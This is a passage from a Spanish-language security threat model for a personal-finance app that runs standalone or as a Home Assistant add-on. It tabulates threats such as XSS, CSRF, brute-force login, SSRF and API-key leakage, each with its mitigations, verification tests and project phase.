| PER-S1 | Perfil malicioso que "se apropia" de ficheros de otra entidad (cabeceras de `match` genéricas) o que invierte signos/tipos para falsear cifras | M/A | Un perfil que entra como YAML (importado o editado a mano) queda con `import_profile.status = 'unverified'`: ni `match` lo propone ni se puede elegir hasta que un administrador lo revisa en la pantalla de verificación (columnas, reglas de tipo, signos, `ignore_rows`, `dedupe`, prueba sobre un fichero); cualquier edición fuera del asistente lo devuelve a `unverified`; `match` solo propone; la vista previa muestra el mapeo tipo→movimiento y los totales; `W_DEDUPE_HIGH` si `dedupe` descarta más del 1 %. Un perfil `positions` con `prices: store` escribe precios `source = 'import'`, que tienen precedencia sobre los de proveedor: la vista previa debe mostrarlos. Los perfiles comunitarios (§4.12) siguen exactamente la misma regla, aunque vengan en la imagen | test (criterio 3.10 de SPEC); prueba manual del asistente | 3 |
| PER-I1 | Un perfil exportado/compartido contiene datos personales (IBAN, nombres en `types` o `ignore_rows`, nombre de la entidad real) | A/M | Al exportar, analizador de datos personales sobre todas las cadenas: IBAN, secuencias de ≥ 8 dígitos, NIF/NIE, correos y `display_name`/alias de los titulares de la instalación; se muestran las claves afectadas y el tipo de dato (sin repetir el valor en logs) y se exige confirmación; el detector es código fijo, no configurable desde el perfil | test con perfiles inventados que contienen esos patrones (criterio 3.11 de SPEC) | 3 |
| PER-T2 | XSS almacenado vía nombre del perfil o cabeceras de columna | M/A | Autoescape de Jinja2; prohibido `|safe` y `Markup()` con datos | CI:semgrep `caudal.no-jinja-safe`; test | 3/5 |
| PER-T3 | Perfil de una versión de esquema distinta interpretado mal | B/M | Campo `schema` obligatorio; versiones futuras o no enteras se rechazan (`E_SCHEMA_FUTURE`); migraciones puras encadenadas y probadas con `demo/profiles/legacy/`; cada importación guarda `import_batch.profile_sha256` | test | 3 |
| PER-T4 | `kind: prices` y reglas de categorización amplían lo que un perfil puede declarar (proveedor, URL, ISIN→ticker) | B/A | Un perfil `prices` solo describe columnas de un fichero de precios (fecha, ISIN/ticker, precio, divisa); no admite proveedor, host, URL, clave ni identificador remoto. Las reglas de categorización **no** forman parte de los perfiles de importación (son datos del hogar, con su propio exportador y analizador de datos personales, INC-I2) | test de esquema (`extra="forbid"`) | 2/3 |

### 4.3 Interfaz web (FastAPI, Jinja2, HTMX, Alpine.js CSP, Chart.js)

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| WEB-T1 | XSS reflejado o almacenado | M/A | Autoescape global (`select_autoescape(default=True)`); CSP de §6.2 con nonce y sin `unsafe-inline`/`unsafe-eval`; Alpine.js build CSP; HTMX con `allowEval:false`, `allowScriptTags:false`, `includeIndicatorStyles:false`, `selfRequestsOnly:true`; prohibido `hx-on` y `js:` en `hx-vals`/`hx-headers`; JSON para Chart.js servido por endpoint o en `<script type="application/json">` con `tojson` | CI:semgrep; test de cabeceras; ZAP baseline | 5/6 |
| WEB-E1 | **XSS en modo Ingress = compromiso de Home Assistant**: el panel se sirve en el mismo origen que HA, cuyo `localStorage` guarda tokens (`hassTokens`) | M/A (crítico) | Igual que WEB-T1, más nonce por petición (impide cargar scripts de otras rutas del mismo origen) y revisión manual de cada plantilla nueva | revisión; test que inyecta `<script>` en todos los campos de texto y comprueba escape | 5 |
| WEB-S1 | CSRF (incluido modo Ingress, donde la cookie de HA viaja sola) | M/A | Token sin estado y sin cookie, en ambos modos: `HMAC-SHA256(secret.key, identidad ‖ caducidad)`, donde la identidad es `user_session.public_id` (independiente) o el `X-Remote-User-Id` validado (Ingress); caduca a las 12 h; viaja en campo de formulario o cabecera `X-CSRF-Token` (HTMX `hx-headers` en `<body>`) y se compara en tiempo constante (SPEC §4.2). Todas las modificaciones van por `POST` (sin `PUT` ni `DELETE`); ningún cambio de estado por `GET`. Defensa adicional: rechazar `POST` con `Sec-Fetch-Site` distinto de `same-origin` cuando esté presente; en modo independiente, si no está, se exige `Origin` igual al propio (esquema y `Host` ya validado), porque el token anónimo de `/login` y `/setup` lo puede obtener cualquiera y sin ese control otra página podría iniciar sesión por la víctima en su propia cuenta (CSRF de inicio de sesión). En Ingress Caudal no conoce el origen de Home Assistant y no hay formularios anónimos: basta el token ligado al usuario. Además, las peticiones de lectura de otro sitio (`Sec-Fetch-Site` `cross-site` o `same-site`) solo se admiten como navegación de nivel superior a una página, nunca a una exportación ni a JSON. Riesgo aceptado: un token sigue siendo válido hasta su caducidad tras cerrar sesión, pero la sesión ya no existe en servidor | test por endpoint (sin token → 403) | 5 |
| WEB-T2 | Inyección SQL | B/A | Solo ORM o `text()` con parámetros enlazados; prohibido formatear SQL | CI:ruff S608, CI:bandit B608, CI:semgrep `caudal.no-sql-format` | 1 |
| WEB-T3 | Asignación masiva / parámetros inesperados | M/M | Modelos pydantic por endpoint con `extra="forbid"`; nunca `**request` en modelos ORM | revisión; test | 3/5 |
| WEB-T4 | Clickjacking | B/M | `frame-ancestors 'self'` (Ingress) / `'none'` (independiente) y `X-Frame-Options` equivalente | test de cabeceras | 5 |
| WEB-I1 | Datos financieros en cachés del navegador o proxies intermedios | M/M | `Cache-Control: no-store` en toda respuesta dinámica y en exportaciones | test de cabeceras | 5 |
| WEB-I2 | Datos sensibles en URL (historial, `Referer`, logs de acceso) | M/M | Caudal no pone importes ni nombres en sus enlaces: usa identificadores opacos o POST. Los filtros de una lista llevan lo que teclea el usuario (R-29); `Referrer-Policy: no-referrer` | revisión; test | 5 |
| WEB-I3 | Mensajes de error con trazas, versiones o valores | M/M | Manejador global de excepciones con mensaje genérico e id de correlación; `debug=False`; sin cabecera `Server` ni versión | test | 5 |
| WEB-D1 | Abuso de endpoints costosos (recalcular TWR/XIRR, exportar) | B/M | Límite de frecuencia por sesión; cálculos cacheados; tiempo máximo | test | 5 |
| WEB-T5 | Redirecciones abiertas (`?next=`) | B/M | `next` solo rutas relativas internas validadas contra la tabla de rutas | test | 5 |
| WEB-T6 | Textos del usuario (nombres de categorías, contrapartes, conceptos, nombres de partidas) dibujados en el **SVG del Sankey**, en el mapa de calor, en gráficos y en los formularios rellenados desde una propuesta (fase 8a, SPEC §5.11 y §5.12) | M/A (crítico en Ingress, WEB-E1) | La geometría la calcula el servidor (`app/reports/layout.py`, `Decimal`, solo números con 2 decimales) y la plantilla la dibuja con atributos de presentación y clases de lista cerrada; los textos solo como contenido de `<text>`/`<title>` con autoescape; sin `style=`, `x-html`, `hx-on` ni `|safe`; datos de gráficos en `<script type="application/json">` con `tojson` y leídos con `textContent`/`JSON.parse`; Chart.js dibuja etiquetas como texto de lienzo; `data-item-edit` con `tojson | forceescape`; enlaces de detalle generados en el servidor con `urlencode` (solo ids, fechas, enumeraciones y claves de 64 hex) | test con `<script>` inventado en todas las pestañas, el Sankey, la exportación y el calendario; test de plantillas sin `style=`/`x-html`/`hx-on` | 8a |
| WEB-E2 | Escalada vertical entre niveles: un `guest` o `viewer` llega a datos o acciones de un nivel superior por rutas olvidadas (fragmentos HTMX, JSON de gráficos, descargas, páginas de error, rutas de la fase en curso) | A/A | Una sola dependencia FastAPI `require_level(<nivel>)` por ruta, sin valor por defecto (la ruta sin declaración no arranca: test que recorre `app.routes`); orden total `guest < viewer < admin`; el nivel se lee de la BD **en cada petición** (nunca del token CSRF, de una cookie ni de una caché de plantilla); los fragmentos HTMX y los JSON exigen el mismo nivel que su página; tabla de rutas × nivel en SPEC §9 con test parametrizado que prueba cada ruta con los tres niveles y sin identidad | test | 5 |
| WEB-I4 | El nivel `guest` («portada sin datos», SPEC §9.1) filtra información: importes, porcentajes, nombres de cuentas, carteras, titulares, entidades, instrumentos o categorías, recuentos, títulos de página, mensajes de error o tiempos de respuesta | M/A | Plantilla de portada propia con contexto construido por una función dedicada que **no recibe** objetos de dominio, solo los campos de la lista cerrada de SPEC §9.1 (decisión abierta 26), que `guest_home_fields` solo puede recortar; sin menú hacia rutas de datos; títulos de página y migas fijos; 403 genérico idéntico (cuerpo, longitud y cabeceras) para cualquier ruta denegada, comprobado **antes** de cargar el objeto, de modo que la respuesta y el tiempo no dependen de que el id exista (sin enumeración de `/accounts/{id}`). Recomendación más restrictiva que SPEC §9.1: mostrar la fecha del último precio y el estado de la tarea diaria, pero **no** la fecha de la última importación (revela cuándo y con qué frecuencia el hogar gestiona sus finanzas); ver D-20. Con MQTT activo los agregados llegan a todos los usuarios de HA (MQT-I3) | test con datos centinela de la demo: ninguna respuesta a `guest` (HTML, HTMX, `.json`, errores) contiene un centinela; test de 403 idéntico con id existente e inexistente | 5 |
| WEB-E3 | Escalada horizontal o bloqueo: un `admin` de Caudal degrada a los administradores iniciales, un usuario cambia su propio nivel o el último administrador se quita el nivel | M/A | Los usuarios de la opción del add-on `admins` (D-15 a) son `admin` fijos y no se pueden degradar desde la app; nadie cambia su propio nivel; nunca se puede quedar la instalación sin `admin` (la operación que lo haría se rechaza dentro de la misma transacción); los cambios de nivel exigen confirmación escrita (en Ingress no hay reautenticación, ING-E3) y quedan en `audit_log` (`user.role_change`, ids de actor y objetivo, nivel anterior y nuevo, sin nombres) | test | 5 |

### 4.4 Ingress de Home Assistant (modo add-on)

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| ING-S1 | Otro add-on (o un proceso de la red `hassio`) conecta directamente al puerto de Caudal saltándose la autenticación de HA | M/A | Middleware ASGI que rechaza (403, sin cuerpo) cualquier conexión cuyo par TCP (`scope["client"]`) no sea `172.30.32.2`; uvicorn **sin** `--proxy-headers` y `forwarded_allow_ips` vacío, de modo que `X-Forwarded-For` no cambie la IP; sin `ports` publicados en `config.yaml`; sin `host_network` | test con cliente simulado desde varias IP y con `X-Forwarded-For` falsificado; prueba manual desde otro add-on (`curl`) | 5 |
| ING-S2 | Cabeceras de identidad (`X-Remote-User-Id`, `X-Remote-User-Name`, `X-Remote-User-Display-Name`, `X-Ingress-Path`) falsificadas | M/A | Solo se leen tras pasar ING-S1; si faltan, 403; `X-Ingress-Path` validado contra `^/api/hassio_ingress/[A-Za-z0-9_-]{1,128}$` antes de usarlo en enlaces | test | 5 |
| ING-E1 | Cualquier usuario de HA abre Caudal (`panel_admin: false`, D-11), incluso por la URL de Ingress sin pasar por el panel, y ve datos o hace acciones que no le corresponden (rutas HTML, fragmentos HTMX y `.json`) | A/A | Autorización **siempre** en Caudal, nunca delegada en `panel_admin` (hay un informe en el foro de HA de que no impide el acceso por URL; se asume que no protege). Nivel por `X-Remote-User-Id` (estable; nunca por `X-Remote-User-Name` ni `Display-Name`, que solo se muestran escapados) en la tabla `ha_user`: `admin` si es un administrador inicial de la opción `admins` (D-15 a) ya ligado a ese id, si no el nivel asignado por un `admin` de Caudal y, si no hay ninguno, **`guest`**. La fila se crea en el primer acceso como `guest`, sin más datos que id, nombre de usuario, nombre visible y última entrada. Falsificación de cabeceras: ING-S1/ING-S2. [V] Que Ingress cree sesiones para usuarios no administradores con `panel_admin: false` | test (matriz ruta × nivel de WEB-E2); manual (criterio 5.2 de SPEC) con un usuario de HA no administrador | 5 |
| ING-E3 | Cambios de nivel que no se aplican a tiempo, o hechos con una sesión de HA robada sin reautenticación posible | M/A | Nivel leído de la BD en cada petición (WEB-E2), sin caché. La opción `admins` se lee en cada arranque y un cambio de opciones reinicia el add-on; quitar un nombre de la lista devuelve al usuario a su nivel asignado en la app (normalmente `guest`; más restrictivo que un `admin` ordinario), y si con ello no queda ningún `admin` efectivo todos ven solo la portada (SPEC 9.1, F5-I1). En Ingress `A+R` equivale a `A`: cambios de nivel, borrado total y exportación completa piden confirmación escrita y se registran. Riesgo residual R-11 | test | 5 |
| ING-E4 | Promoción indebida a `admin`: (1) un `admin` de Caudal comprometido o malintencionado (o su sesión de HA robada) promueve a otro usuario o a una cuenta controlada por el atacante; (2) suplantación de un nombre de la opción `admins`: un usuario de HA que todavía no ha entrado en Caudal está en la lista y otro usuario de HA se crea o se renombra con ese nombre antes de su primer acceso, o un nombre se reutiliza tras borrar o renombrar al usuario original | M/A | (1) Promover a `admin` es una acción con confirmación escrita, registrada en `audit_log` (`user.role_change`) y notificada con un aviso persistente a todos los `admin` en su siguiente acceso («X ha pasado a administrador por Y»), que solo se descarta a mano; los administradores iniciales no se pueden degradar, así que siempre pueden revertir la promoción. (2) Ligado nombre → `X-Remote-User-Id` en el primer acceso de ese nombre (confianza en el primer uso): solo los administradores de HA crean o renombran usuarios de HA y editan las opciones del add-on, así que la suplantación exige ya ser administrador de HA (fuera de alcance, §2); si después otro id presenta un nombre ya ligado, se niega `admin`, queda en `guest` y se avisa a los `admin` y en el log (sin el nombre); la pantalla de usuarios de HA muestra, para cada administrador inicial, si está ligado y desde cuándo. **[V]** si HA permite cambiar el nombre de usuario | test (nombre ya ligado con otro id, promoción con aviso) | 5 |
| ING-E5 | Acceso por adelantado (0.1.0.dev14): una concesión `viewer` por nombre se la lleva el primer id que presente ese nombre, así que otro usuario de HA creado o renombrado con él antes del primer acceso del destinatario vería los datos; un administrador revocado en paralelo sigue actuando con su petición en vuelo | M | Solo `viewer`, nunca `admin` (código y CHECK); una concesión sin usar no cuenta como administrador; la pantalla y la documentación recomiendan el ID; crear o renombrar usuarios de HA exige ser administrador de HA (fuera de alcance, §2). **Riesgo aceptado** para la concesión por nombre. Cada escritura de niveles y concesiones comprueba dentro de `BEGIN IMMEDIATE` que su autor sigue siendo administrador efectivo (`E_FORBIDDEN`) | test (concesión por id y por nombre, nombre ya visto, revocaciones cruzadas) | dev14 |
| ING-I1 | Las cabeceras de identidad de HA (nombre de usuario y visible) acaban en logs o en respuestas a otros usuarios | M/M | Se guardan solo para la pantalla de niveles (visible para `admin`); en logs y `audit_log` solo el id interno de la fila, nunca el nombre | test de logs con nombre centinela | 5 |
| ING-E2 | Otro add-on con Ingress comparte origen con Caudal: su JS puede leer el DOM de Caudal o hacer peticiones con la sesión Ingress | B/A | No eliminable (diseño de HA). Mitigación parcial: nonce de CSP, `no-store`, sin datos en `localStorage`; documentarlo como riesgo residual R-02 | revisión | 5 |
| ING-D1 | Cabeceras que Caudal emite afectan a todo el origen de HA (HSTS, `Clear-Site-Data`, cookies de ruta `/`) | M/A | En modo Ingress **no** se emiten `Strict-Transport-Security` ni `Clear-Site-Data`; no se fijan cookies propias (ver §6.3) | test de cabeceras por modo | 5 |
| ING-T1 | El modo se decide por una variable manipulable y el add-on acaba en modo sin autenticación | B/A | El modo Ingress se activa solo si existe `SUPERVISOR_TOKEN` y la opción del add-on; no hay modo "sin autenticación" | test de arranque | 5 |

### 4.5 Modo independiente y autenticación

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| AUT-S1 | Fuerza bruta o relleno de credenciales | A/A | argon2id (`argon2-cffi`, `t=3, m=65536 KiB, p=4`, RFC 9106 opción 2) sobre HMAC con `pepper.key`, con un semáforo global de 2 operaciones (sin hueco en 2 s, `503 E_LOGIN_BUSY`, sin contar el intento). Tres retardos, ninguno con bloqueo permanente: (1) en memoria, exponencial por par (cuenta, IP), 1 s doblando hasta 15 min; (2) en memoria, exponencial por IP, mismo tope; (3) persistente por cuenta e independiente de la IP, más lento, contra ataques distribuidos: desde el fallo 21 desde el último acceso correcto (`app_user.failed_logins`, `next_attempt_at`), `2^(n-21)` s hasta 15 min como máximo; lo borran un acceso correcto o un restablecimiento de la contraseña; las cuentas inexistentes siguen la misma regla en memoria (24 h). El intento se reserva bajo cerrojo antes de verificar y se devuelve si acierta (F5-M1). Código, cuerpo y `Retry-After` son idénticos para cuentas existentes e inexistentes en los tres retardos (el persistente incluido: una cuenta inexistente no puede responder distinto tras 20 fallos) (AUT-I1, F5-B7), salvo tras 24 h sin intentos, un reinicio o el desalojo de la tabla en memoria (F5d-B1, abierto). Un tercero puede mantener una cuenta en el retardo persistente (como mucho 15 min por intento), pero nunca bloquearla de forma permanente (riesgo de ASVS 2.2.1 aceptado). `audit_log` `login.fail` | test (`tests/api/test_review5_auth.py`, `tests/api/test_standalone.py`; el retardo persistente por cuenta necesita su test al integrarse, revisor I6) | 5 |
| AUT-S2 | Toma de la instalación recién arrancada (asistente de primer usuario expuesto) | M/A | `/setup` solo existe mientras no hay usuarios y exige un token de un solo uso de 128 bits escrito en el log del contenedor al primer arranque (o pasado por variable de entorno); caduca en 24 h; solo se guarda su huella (`setting.setup_token_sha256`, `setup_token_expires_at`); sin cuentas por defecto | test | 5 |
| AUT-S3 | Contraseñas débiles o filtradas | A/M | Mínimo 12, máximo 128 caracteres, Unicode, sin reglas de composición ni caducidad, pegado permitido; comprobación contra lista local de contraseñas comunes (sin consulta externa) | test | 5 |
| AUT-I1 | Enumeración de usuarios por mensajes o tiempos | M/B | Mensaje único; verificación argon2 contra hash ficticio si el usuario no existe | test | 5 |
| AUT-S4 | Robo o fijación de sesión | M/A | Token de 256 bits (`secrets.token_urlsafe(32)`), guardado en BD solo como `user_session.token_sha256`; la sesión se identifica en pantalla por `public_id`, nunca por el token; regenerado al autenticar; cookie `__Host-caudal_session; Path=/; Secure; HttpOnly; SameSite=Strict`; caducidad por inactividad 30 min y absoluta 12 h; cierre de sesión invalida en servidor; listado y cierre de otras sesiones; al cambiar contraseña se cierran las demás | test | 5 |
| AUT-S5 | DNS rebinding contra una instalación en la LAN (sobre todo antes de crear el primer usuario) | M/A | `TrustedHostMiddleware` con `allowed_hosts` (en `CAUDAL_TLS=off`, fijado a `localhost`, `127.0.0.1`, `[::1]`; en los demás modos, nombres exactos sin comodines); `Host` no permitido → 400 | test | 5 |
| AUT-I2 | Tráfico en claro en la LAN (contraseña y cookie de sesión capturables) | M/A | D-06 resuelta: TLS propio **opcional** con los modos de SPEC §9.2 (`off` solo loopback, `proxy`, `cert`, `self-signed`); no existe modo HTTP para la LAN (D-14). El esquema `https` solo se cree con TLS directo o con `X-Forwarded-Proto` de un proxy de `CAUDAL_TRUSTED_PROXIES`. Amenazas de cada modo en §6.2 (TLS-S1 a TLS-S3, TLS-I1) | test de configuración por modo; manual | 5 |
| AUT-E1 | Usuario `viewer` o `guest` modifica datos, ve datos que no le corresponden o gestiona usuarios | M/A | Niveles cerrados `admin`, `viewer`, `guest` (`app_user.role`), mismo modelo que en Ingress; comprobación por dependencia FastAPI en cada ruta (`G`, `V`, `A`, `A+R`), denegar por defecto; test que recorre todas las rutas registradas y exige declaración de nivel (WEB-E2, WEB-I4) | test | 5 |
| AUT-E2 | Operaciones sensibles con sesión robada (cambiar contraseña, gestionar usuarios y niveles, `/export/data`, `/export/profiles`, `/settings/wipe`, alta o cambio de claves de API de proveedores) | M/A | Rutas `A+R`: `user_session.reauth_at` de menos de 5 min (vía `/reauth`, con contraseña; sin TOTP, D-02 rechazada) | test | 5 |
| AUT-S7 | Sin segundo factor (D-02 rechazada): una contraseña robada o adivinada da acceso completo, incluido el de administrador | M/A | Compensaciones: argon2id con pimienta (AUT-S1); retardos exponenciales en memoria por (cuenta, IP) y por IP, más el retardo persistente por cuenta, independiente de la IP, desde el fallo 21 desde el último acceso correcto (hasta 15 min, sin bloqueo permanente; respuestas idénticas para cuentas inexistentes); contraseñas ≥ 12 con lista local de comunes (AUT-S3); caducidad de sesión 30 min/12 h; reautenticación para `A+R`; al iniciar sesión se muestran los intentos fallidos desde el último acceso correcto (ASVS 2.2.3); `audit_log` de `login.*`; documentación que desaconseja exponer el modo independiente a Internet sin VPN o proxy con autenticación propia (p. ej. un proveedor de identidad delante). Desviación ASVS en §7.1 | test; documentación | 5 |
| AUT-S6 | IP falsificada en `X-Forwarded-For` para eludir el límite de intentos detrás de proxy | M/M | Solo se confía en `X-Forwarded-For` de IP de proxy configuradas explícitamente (`CAUDAL_TRUSTED_PROXIES`, que se traslada a `forwarded_allow_ips` de uvicorn; vacía por defecto y obligatoria en `CAUDAL_TLS=proxy`) | test | 5 |
| AUT-R1 | Acciones administrativas sin rastro | B/M | `audit_log` registra altas, bajas, cambios de nivel (`user.role_change`, en ambos modos, con ids y sin nombres), inicios y fallos de sesión (`login.ok`, `login.fail`), exportaciones (`export.data`) y alta/cambio/borrado de claves de API (`provider_key.set`/`.delete`, sin el valor), con `outcome` | test | 5 |

### 4.6 Proveedores de precios

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| PRE-T1 | SSRF o salida a dominios no previstos | B/A | Cada proveedor declara en código `hosts: ClassVar[frozenset[str]]`; un único `GuardedHttpClient` (`httpx` con transporte propio) comprueba esquema `https`, host exacto y puerto 443 antes de conectar; sin seguir redirecciones fuera de la lista; `trust_env=False`; ninguna URL ni host configurable. **Excepciones cerradas**, solo en modo add-on y desde `app/ha`: `GET http://supervisor/services/mqtt` (SUP-1, §4.7) (no hay acceso a la API de Core: SUP-3 descartada por D-15 a). Destino aparte y solo a petición de un `admin`: la descarga del catálogo de perfiles, con su propio cliente y lista blanca (COM-D3, §4.12) | test que intercepta toda salida de red (criterio 2.3 de SPEC) y prueba host fuera de lista y redirección; CI:semgrep `caudal.http-only-in-prices` | 2 |
| PRE-T2 | Inyección en la URL a través de ISIN/ticker | B/M | ISIN validado con formato y dígito de control (ISO 6166); ticker `^[A-Z0-9.^=-]{1,20}$`; parámetros codificados por `httpx`, nunca concatenados | test + hypothesis | 2 |
| PRE-T3 | Respuesta manipulada o errónea (MITM, proveedor comprometido o cambio de formato) que falsea valoraciones | M/A | TLS verificado (certifi); esquema estricto de respuesta; tamaño ≤ 5 MiB; tiempo ≤ 15 s, 3 reintentos; precio > 0 y finito con el analizador de números de SPEC §4.1, divisa igual a `instrument.currency`, fechas dentro del rango pedido y no futuras; variación > 25 % respecto al precio anterior guardada con `price.needs_review = 1`, que **no se usa para valorar** hasta que el usuario la acepta (mientras, precio anterior y aviso `stale_price`); `price.source`/`provider`; un proveedor nunca sobrescribe precios `manual`, `csv` ni `import` | test con respuestas falsas (criterio 2.4 de SPEC) | 2 |
| PRE-I1 | El proveedor (o un observador) deduce qué posee el hogar y su IP | A/M | Solo se envían ISIN/ticker, el identificador del instrumento en el proveedor (`provider_symbol`), divisa y fechas y, si el proveedor la exige, la clave de API del usuario; nada más (regla aprobada por el mantenedor el 2026-12-20 para `CLAUDE.md`; PRE-I3); sin cookies persistentes ni identificadores; `User-Agent` genérico sin versión; consultas con retardo aleatorio; proveedores desactivables uno a uno (`setting.providers_enabled`, por defecto solo `ecb`) y con interruptor global; aviso claro en ajustes | revisión; test de que la petición no lleva más parámetros | 2 |
| PRE-D1 | Proveedor caído o con límite de frecuencia | A/B | Caché en BD, reintentos con espera exponencial, precio manual y CSV de precios siempre disponibles | test | 2 |
| PRE-E1 | Fuente no oficial (scraping) cambia y fuerza código frágil | M/M | Proveedores no oficiales desactivados por defecto, activación explícita con aviso sobre lo que se envía y las condiciones de uso (D-08). Si el proveedor devuelve HTML: parser de la biblioteca estándar sin ejecución, ≤ 5 MiB, solo extracción de valores concretos; cualquier desviación del formato esperado = fallo del proveedor, nunca un precio "aproximado" | revisión; test con HTML hostil | 2 |

Ampliación del 2026-12-20: **descarga automática diaria** de precios de fondos por ISIN, ETF, ETC y
acciones, con varios proveedores enchufables; algunos no oficiales (desactivados por defecto) y
otros que exigen una clave de API del usuario.

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| PRE-E2 | "Enchufable" interpretado como carga dinámica de código de terceros (paquetes con `entry_points`, módulos en `/data`, URL de "plantilla de proveedor") | M/A | Registro **estático** en código (`PROVIDERS: tuple[type[PriceProvider], ...]` en `app/prices/registry.py`, nombre propuesto); prohibido `importlib`, `entry_points`, `__import__` y cualquier carga desde `/data`; un proveedor nuevo es un PR revisado con sus `hosts` declarados | CI:semgrep `caudal.no-dynamic-provider`; revisión | 2 |
| PRE-I2 | Fuga de la clave de API del usuario (logs, excepciones y trazas de `httpx`, URL con la clave en la query, `audit_log`, exportaciones, copias de perfiles, respuestas HTML, mensajes de error del proveedor que la repiten, copias de HA) | M/A | Almacenamiento en `/data/provider_keys.json` (`0600`, fuera de SQLite y de toda exportación; D-16); campo de solo escritura en la interfaz (se muestra solo «configurada» y los 4 últimos caracteres); se envía en el parámetro o cabecera que el proveedor declara en código, preferentemente cabecera y **nunca en la ruta**; si va en la query, el `GuardedHttpClient` la marca como secreto y **redacta** URL y cabeceras antes de cualquier registro o excepción (`httpx.HTTPStatusError` y `RequestError` incluyen la URL: se capturan y se relanzan sin ella); loggers `httpx` y `httpcore` a `WARNING` (en `INFO`, `httpx` registra la URL completa de cada petición); los cuerpos de error del proveedor no se registran ni se muestran; excluida de la exportación completa, de `/export/profiles` y de cualquier diagnóstico. Las copias de HA sí la contienen (D-01, R-15) | test con clave centinela en logs, `audit_log`, exportaciones, respuestas y excepciones simuladas; CI:semgrep `caudal.no-secret-log` | 2 |
| PRE-S1 | Clave robada o revocada; rotación | M/M | Sustituir la clave es una acción `A+R` que sobrescribe el valor (sin historial) y prueba la conexión; borrar la elimina del fichero; un `401/403` del proveedor desactiva ese proveedor y avisa en la interfaz sin reintentar en bucle; documentar que la clave da acceso a la cuenta del usuario en el proveedor y que conviene una clave dedicada, con el mínimo de permisos y cuota | test | 2 |
| PRE-I3 | Con clave de API, el proveedor liga los instrumentos del hogar a una identidad (su cuenta), no solo a una IP; con varios proveedores y respaldo, cada uno aprende la cartera; el usuario acepta condiciones de terceros | A/M | Aviso al activar cada proveedor con clave («sabrá qué instrumentos tienes y lo asociará a tu cuenta») y en los no oficiales «entiendo» (SPEC §7.2); solo se consultan instrumentos con `pricing = 'auto'` y posición reciente; respaldo solo por el orden de fuentes del instrumento. **Diferencia con SPEC §7.2**: `resolve()` se llama en cada proveedor activo que cubre el `kind`, lo que envía todo ISIN a todos ellos; recomendación más restrictiva (D-19): resolver solo con el proveedor de mayor prioridad y pasar al siguiente solo si no resuelve o si el usuario lo pide | revisión; test de que no se consulta un instrumento sin posición ni un proveedor no asignado | 2 |
| PRE-T4 | Resolución de identificadores: candidatos devueltos por el proveedor (nombres, mercados, divisas: texto no confiable) mostrados en pantalla; `provider_symbol` usado en la ruta de la petición (inyección de ruta, otro host); resolución equivocada que valora con el precio de otro instrumento o clase | M/A | `provider_symbol` validado con `^[A-Za-z0-9._-]{1,40}$` (SPEC §7.1) también cuando lo escribe el usuario, como segmento codificado por `httpx`, nunca concatenado, y el host sigue siendo el de la lista; textos de candidatos normalizados (SUB-T6), truncados a 200 caracteres, como mucho 20 candidatos, siempre con autoescape y nunca en atributos `hx-*`; sin resolución automática: el administrador confirma siempre un candidato de una resolución reciente con la divisa del instrumento (sin divisa, solo si el proveedor la comprueba en cada cotización); la primera descarga de una fuente nueva se compara con el precio aceptado de otra fuente más cercano y, si difiere > 25 %, todo su histórico queda en `needs_review` (SPEC §7.2; DECISIONS, fase 2) | test + hypothesis; test de XSS con candidatos hostiles | 2 |
| PRE-T6 | Más proveedores y formatos: más hosts en la lista blanca, respuestas CSV además de JSON, cuotas y bloqueos | M/M | Cada host nuevo es un cambio de código revisado por `seguridad` (sin comodines de subdominio); las respuestas CSV pasan por un analizador con los límites de §4.1 (tamaño, filas, `csv.field_size_limit`) y el analizador de números de SPEC §4.1; tras 5 fallos seguidos, aviso y espera exponencial (SPEC §7.2); `Retry-After` respetado con tope | test por proveedor con respuestas falsas | 2 |
| PRE-D2 | La tarea diaria automática agota cuotas, bloquea el arranque o se dispara en bucle | M/B | Una ejecución diaria con ventana aleatoria; como máximo una petición de la tarea por instrumento y proveedor y día (más los reintentos de PRE-T3); un botón puede repetirla, cada 5 minutos como mucho y sin tocar lo que la tarea necesita, salvo la primera pulsación del día (1.1.2, §8.16); presupuesto de peticiones por proveedor en código; la tarea corre fuera del hilo de peticiones y con tiempo máximo total | test | 2 |
| PRE-T5 | Perfiles `kind: prices` cargan precios manipulados con precedencia sobre los de proveedor | M/A | Solo `admin`; vista previa obligatoria con saltos > 25 % marcados (`needs_review`); `source = 'csv'`/`'import'` visible en la serie; mismos límites de fichero que §4.1 | test | 2/3 |

### 4.7 MQTT (sensores de Home Assistant)

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| MQT-I1 | Cualquier cliente del broker (u otro add-on) lee el patrimonio publicado | A/M | Solo agregados (SPEC §11); `setting.mqtt_enabled = false` por defecto; cada sensor activable por separado (`mqtt_sensors`; los de titular, desactivados por defecto); redondeo opcional (`mqtt_rounding`: 1, 10, 100 o 1 000); sin atributos adicionales, salvo los de la alerta de precio (`price_alert`, 2026-12-21: recuento y, si hay alerta, porcentaje entero del mayor movimiento y sentido; sensor desactivado por defecto, con el aviso de MQT-I3; nunca decimales, fecha, nombre ni identificador del instrumento, F7-M2); documentar que los valores son visibles para todos los usuarios de HA y clientes del broker | test de que el contenido publicado es exactamente la lista de agregados | 5 |
| MQT-S1 | Credenciales MQTT débiles o en el código/opciones | M/M | Credenciales obtenidas de la API `services` de Supervisor (`services: ["mqtt:want"]`); nunca en logs; en modo independiente, MQTT no disponible en 1.0 (D-05, aprobada). Residual: `mqtt:want` se concede al instalar, así que código que se ejecutara dentro de Caudal puede pedir las credenciales del broker al Supervisor y publicar en él aunque los sensores estén desactivados; con el broker habitual esas credenciales leen y escriben todos los temas (lectura de dispositivos y envío de órdenes) | revisión; test | 5 |
| MQT-I3 | MQTT anula el nivel `guest`: los sensores publican el patrimonio y, si se activan, los de ahorro (`last_month_savings`, `savings_rate_12m`) a todos los usuarios de HA, incluidos los que en Caudal solo ven la portada | A/M | MQTT desactivado por defecto (aprobado); sensores por titular y de ahorro desactivados hasta activarlos uno a uno (SPEC §14, 11); el aviso al activar MQTT y cada uno de esos sensores dice expresamente que los usuarios `guest` de Caudal verán esos valores en HA; redondeo opcional. Riesgo residual R-17 | revisión del texto del aviso; test de la lista publicada | 5 |
